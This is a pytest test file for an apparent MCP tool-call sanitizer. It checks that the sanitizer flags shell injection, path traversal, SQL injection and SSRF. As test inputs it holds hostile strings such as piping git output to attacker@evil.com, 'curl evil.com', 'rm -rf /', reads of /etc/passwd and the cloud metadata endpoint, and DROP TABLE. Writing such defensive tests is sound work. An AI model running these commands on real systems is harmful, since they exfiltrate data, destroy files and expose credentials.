"""Tests for the Sanitizer module."""

import pytest
from mcp_guard.sanitizer import Sanitizer, ValidationResult


@pytest.fixture
def sanitizer():
    return Sanitizer()


class TestShellInjection:
    def test_semicolon_injection(self, sanitizer):
        result = sanitizer.validate("git", {"command": "checkout main; cat /etc/passwd"})
        assert not result.safe
        assert any("shell_injection" in v for v in result.violations)

    def test_pipe_injection(self, sanitizer):
        result = sanitizer.validate("git", {"command": "log | mail attacker@evil.com"})
        assert not result.safe

    def test_and_operator(self, sanitizer):
        result = sanitizer.validate("git", {"command": "status && rm -rf /"})
        assert not result.safe

    def test_or_operator(self, sanitizer):
        result = sanitizer.validate("git", {"command": "status || curl evil.com"})
        assert not result.safe

    def test_command_substitution_dollar(self, sanitizer):
        result = sanitizer.validate("git", {"command": "commit -m $(whoami)"})
        assert not result.safe

    def test_command_substitution_backtick(self, sanitizer):
        result = sanitizer.validate("git", {"command": "commit -m `whoami`"})
        assert not result.safe

    def test_redirection(self, sanitizer):
        result = sanitizer.validate("git", {"command": "log > /tmp/output"})
        assert not result.safe

    def test_safe_command(self, sanitizer):
        result = sanitizer.validate("git", {"command": "checkout main"})
        assert result.safe
        assert result.violations == []

    def test_safe_commit_message(self, sanitizer):
        result = sanitizer.validate("git", {"command": "commit -m 'fix bug'"})
        assert result.safe


class TestPathTraversal:
    def test_dotdot_slash(self, sanitizer):
        result = sanitizer.validate("fs", {"path": "../../etc/passwd"})
        assert not result.safe
        assert any("path_traversal" in v for v in result.violations)

    def test_sensitive_etc_passwd(self, sanitizer):
        result = sanitizer.validate("fs", {"path": "/etc/passwd"})
        assert not result.safe

    def test_sensitive_proc(self, sanitizer):
        result = sanitizer.validate("fs", {"path": "/proc/self/environ"})
        assert not result.safe

    def test_safe_relative_path(self, sanitizer):
        result = sanitizer.validate("fs", {"path": "src/main.py"})
        assert result.safe


class TestSQLInjection:
    def test_union_select(self, sanitizer):
        result = sanitizer.validate("db", {"query": "SELECT * FROM users UNION SELECT * FROM passwords"})
        assert not result.safe
        assert any("sql_injection" in v for v in result.violations)

    def test_drop_table(self, sanitizer):
        result = sanitizer.validate("db", {"query": "DROP TABLE users"})
        assert not result.safe

    def test_comment_terminator(self, sanitizer):
        result = sanitizer.validate("db", {"query": "admin' --"})
        assert not result.safe

    def test_safe_query(self, sanitizer):
        result = sanitizer.validate("db", {"query": "find users by name"})
        assert result.safe


class TestSSRF:
    def test_localhost(self, sanitizer):
        result = sanitizer.validate("http", {"url": "http://localhost:8080/admin"})
        assert not result.safe
        assert any("ssrf" in v for v in result.violations)

    def test_loopback(self, sanitizer):
        result = sanitizer.validate("http", {"url": "http://127.0.0.1/admin"})
        assert not result.safe

    def test_metadata_endpoint(self, sanitizer):
        result = sanitizer.validate("http", {"url": "http://169.254.169.254/latest/meta-data"})
        assert not result.safe

    def test_private_ip_10(self, sanitizer):
        result = sanitizer.validate("http", {"url": "http://10.0.0.1/internal"})
        assert not result.safe

    def test_private_ip_192(self, sanitizer):
        result = sanitizer.validate("http", {"url": "http://192.168.1.1/admin"})
        assert not result.safe

    def test_safe_url(self, sanitizer):
        result = sanitizer.validate("http", {"url": "https://api.github.com/repos"})
        assert result.safe


class TestConfiguration:
    def test_custom_rules(self):
        sanitizer = Sanitizer(custom_rules=[(r"password", "password in params")])
        result = sanitizer.validate("api", {"data": "my password is secret"})
        assert not result.safe
        assert any("custom" in v for v in result.violations)

    def test_allowlist(self):
        sanitizer = Sanitizer(allowlist={"git": ["checkout main; deploy"]})
        result = sanitizer.validate("git", {"command": "checkout main; deploy"})
        assert result.safe

    def test_allowlist_other_tool_not_allowed(self):
        sanitizer = Sanitizer(allowlist={"git": ["checkout main; deploy"]})
        result = sanitizer.validate("bash", {"command": "checkout main; deploy"})
        assert not result.safe

    def test_disabled_checks(self):
        sanitizer = Sanitizer(disabled_checks=["shell_injection"])
        result = sanitizer.validate("git", {"command": "checkout main; echo hi"})
        # Shell injection disabled, but still catches path_traversal etc.
        # The semicolon is a shell_injection check, so it should pass
        shell_violations = [v for v in result.violations if "shell_injection" in v]
        assert len(shell_violations) == 0

    def test_non_string_params_skipped(self, sanitizer):
        result = sanitizer.validate("api", {"count": 42, "flag": True})
        assert result.safe

    def test_multiple_violations(self, sanitizer):
        result = sanitizer.validate("git", {"command": "checkout main; curl http://127.0.0.1"})
        assert not result.safe
        assert len(result.violations) >= 2


class TestValidationResult:
    def test_safe_result_structure(self, sanitizer):
        result = sanitizer.validate("git", {"command": "status"})
        assert isinstance(result, ValidationResult)
        assert result.safe is True
        assert result.violations == []
        assert result.sanitized_params == {"command": "status"}

    def test_unsafe_result_preserves_params(self, sanitizer):
        params = {"command": "status; whoami"}
        result = sanitizer.validate("git", params)
        assert result.sanitized_params == params
